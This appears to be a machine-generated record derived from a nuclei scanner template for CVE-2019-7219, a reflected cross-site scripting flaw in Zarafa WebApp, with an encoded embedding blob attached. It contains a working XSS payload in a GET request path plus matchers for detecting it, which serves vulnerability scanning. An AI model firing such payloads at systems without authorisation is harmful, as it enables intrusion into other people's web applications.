# Slot: faa6a15e2a37db9a
## Domain
security/nuclei/medium

## Invariant
Zarafa WebApp <=2.0.1.47791 - Cross-Site Scripting

## Context
tags: cve, cve2019, zarafa, xss, vuln
cwe: CWE-79
provenance: nuclei-templates/http/cves/2019/CVE-2019-7219.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/webapp/?fccc%27\\%22%3E%3Csvg/onload=alert(/xss/)%3E']

## Gate
- word part=body values=['<svg/onload=alert(/xss/)>'] cond=or
- word part=header values=['text/html'] cond=or
- status part=body values=[200] cond=or

## Embedding
3fv29Q4B9wnzExPtBwn/++8HDQMQDRbq8g0D9v7P+u7yAQ0J7fsFDRYP9gr27AINAwcT/PsV/vQUAPkS+gXSIQoJ8O7y/fwAAxUMDAnq+en3/wMFCQP8GRUC+/0r+uAEFAf8f/kL9vgZBO/fCQULAxbm/+z6DQcOAe0XBA4PAhXvFA0TBAAIDwYLB/n9/Pf7Awv9Dffm+BnqAOUR+AH6///u+TAK0gEIAwf8C/TmAPkHDgYVAw7qHwQD++8FC+/t6QIBCgAIBuMxFPb88PwF+vsO/g0c+OIB+RwTDPX68JHv9QXxBAbxFhclF/ba8QcJ+/IF9ecF/Aj8IgD06QgG+eEICfwJCv0K+wboAAD/ARL+9BH5GhL87Qf6+hH2+/Hz/BLpHfz9Kf0FBQr1+voFAPMGBQcN/gIOAv7r7fIE7pz7BA/56wff7Av+AgAB/hAY8wf3AAMuD/8H8AoDBeADDw0HDPr6BvrtA/T+AO4O+g7v/v7z+QkRCvP3+AH8Ag/z

## Metadata
- source: marked
- severity: medium
